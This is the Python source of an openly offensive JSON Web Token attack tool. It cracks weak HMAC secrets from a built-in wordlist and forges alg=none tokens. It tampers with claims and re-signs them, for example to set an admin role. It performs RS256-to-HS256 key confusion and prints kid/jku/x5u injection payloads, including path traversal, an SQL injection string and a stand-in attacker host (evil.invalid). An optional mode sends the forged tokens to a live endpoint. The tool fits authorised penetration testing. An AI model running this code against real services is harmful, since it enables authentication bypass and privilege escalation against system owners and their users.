#!/usr/bin/env python3
"""offensive-jwt - JSON Web Token attack operator.

Decode, weak-HMAC crack (streaming wordlist), alg=none forgery, kid/jku/x5u
injection, RS256->HS256 key confusion when the public key is known, and claim
tampering with re-sign. All offline unless --verify is given.
"""
import argparse
import base64
import hashlib
import hmac
import json
import os
import sys
import time

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log

DEFAULT_WORDS = ["secret", "secretkey", "secret_key", "changeme", "password",
                 "admin", "admin123", "root", "jwt", "jwtsecret", "jwt_secret",
                 "token", "supersecret", "your-256-bit-secret", "test", "test123",
                 "dev", "development", "staging", "prod", "s3cr3t", "P@ssw0rd",
                 "password123", "qwerty", "letmein", "key", "mysecret"]


def b64d(s):
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s.encode())


def b64e(raw):
    if isinstance(raw, str):
        raw = raw.encode()
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")


def decode(tok):
    parts = tok.split(".")
    if len(parts) < 2:
        raise ValueError("bukan JWT")
    return json.loads(b64d(parts[0])), json.loads(b64d(parts[1])), parts


def sign_hs(header, payload, secret, alg="HS256"):
    fn = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}[alg]
    h = b64e(json.dumps(header, separators=(",", ":")))
    p = b64e(json.dumps(payload, separators=(",", ":")))
    msg = f"{h}.{p}".encode()
    key = secret.encode() if isinstance(secret, str) else secret
    return f"{h}.{p}.{b64e(hmac.new(key, msg, fn).digest())}"


def crack(tok, words, alg):
    fn = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}[alg]
    parts = tok.split(".")
    msg = f"{parts[0]}.{parts[1]}".encode()
    real = parts[2]
    for w in words:
        sig = hmac.new(w.encode(), msg, fn).digest()
        if b64e(sig) == real:
            return w
    return None


def run(a):
    log.banner("jwt")
    tok = a.token
    if tok.startswith("@"):
        tok = open(tok[1:]).read().strip()
    try:
        header, claims, parts = decode(tok)
    except Exception as e:
        log.err(f"parse gagal: {e}")
        return 1

    log.table([(k, str(v)) for k, v in header.items()], ["header", "value"])
    print()
    log.table([(k, str(v)[:68]) for k, v in claims.items()], ["claim", "value"])
    if "exp" in claims:
        left = claims["exp"] - int(time.time())
        (log.warn if left < 0 else log.info)(
            f"exp {'EXPIRED' if left < 0 else f'{left}s lagi'}")

    alg = str(header.get("alg", "none"))
    results = {"header": header, "claims": claims, "alg": alg}

    print()
    log.info("[1] alg=none forgery")
    none_tok = ""
    for variant in ("none", "None", "NONE", "nOnE"):
        for sig in ("", "x"):
            t = f"{b64e(json.dumps({'alg': variant, 'typ': 'JWT'}))}.{parts[1]}.{sig}"
            log.raw("    " + t)
            none_tok = none_tok or t
    results["none_token"] = none_tok

    print()
    log.info("[2] weak HMAC secret")
    if alg.startswith("HS"):
        words = log.read_list(a.wordlist) if a.wordlist else DEFAULT_WORDS
        secret = crack(tok, words, alg)
        if secret:
            log.ok(f"SECRET = {secret!r}")
            results["secret"] = secret
            forged = sign_hs({"alg": alg, "typ": "JWT"}, claims, secret, alg)
            log.raw("    " + forged)
            if a.evidence:
                log.save(a.evidence, "jwt-forged.txt", forged)
        else:
            log.warn(f"tidak ada di {len(words)} kata; hashcat -m 16500")
    else:
        log.info(f"alg={alg}; coba key confusion (RS->HS) di bawah")

    print()
    log.info("[3] claim tampering")
    tampered = dict(claims)
    for kv in (a.set or []):
        if "=" in kv:
            k, v = kv.split("=", 1)
            tampered[k] = json.loads(v) if v.lower() in ("true", "false") or v.isdigit() else v
            log.raw(f"    {k} = {tampered[k]!r}")
    if a.set:
        sec = results.get("secret")
        if sec:
            t = sign_hs({"alg": alg, "typ": "JWT"}, tampered, sec, alg)
            log.raw("    forged: " + t)
            results["tampered_token"] = t
        else:
            log.warn("butuh secret untuk menandatangani ulang")

    print()
    log.info("[4] header injection")
    for kid in ("../../../../dev/null", "file:///etc/passwd", "http://evil.invalid/jwks.json",
                "' UNION SELECT 'secret'-- -", "../../../tmp/x"):
        log.raw(f"    kid={kid}")
    log.raw("    jku=https://evil.invalid/jwks.json  x5u=https://evil.invalid/c.pem")

    if a.pubkey:
        print()
        log.info("[5] RS256 -> HS256 key confusion")
        keybytes = open(a.pubkey, "rb").read()
        hs = sign_hs({"alg": "HS256", "typ": "JWT"}, claims, keybytes, "HS256")
        log.raw("    " + hs)
        results["confusion_token"] = hs

    if a.verify:
        print()
        log.info("[6] verifikasi ke target")
        sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
        from mred import net
        for label in ("none", "tampered", "confusion"):
            t = results.get(f"{label}_token")
            if not t or not a.url:
                continue
            r = net.get(a.url, headers={"Authorization": f"Bearer {t}"}, timeout=10)
            log.ok(f"{label}: status {r.status} len {r.length}")

    if a.evidence:
        log.evidence(a.evidence, "jwt.jsonl", {"alg": alg, "secret": results.get("secret"),
                                              "claims": claims})
    return 0


def add_args(p):
    p.add_argument("token", help="JWT atau @file")
    p.add_argument("--wordlist", default="")
    p.add_argument("--set", nargs="*", default=None, help="claim baru: role=admin")
    p.add_argument("--pubkey", default="", help="PEM publik untuk RS->HS")
    p.add_argument("--url", default="", help="endpoint untuk --verify")
    p.add_argument("--verify", action="store_true")
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_jwt", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
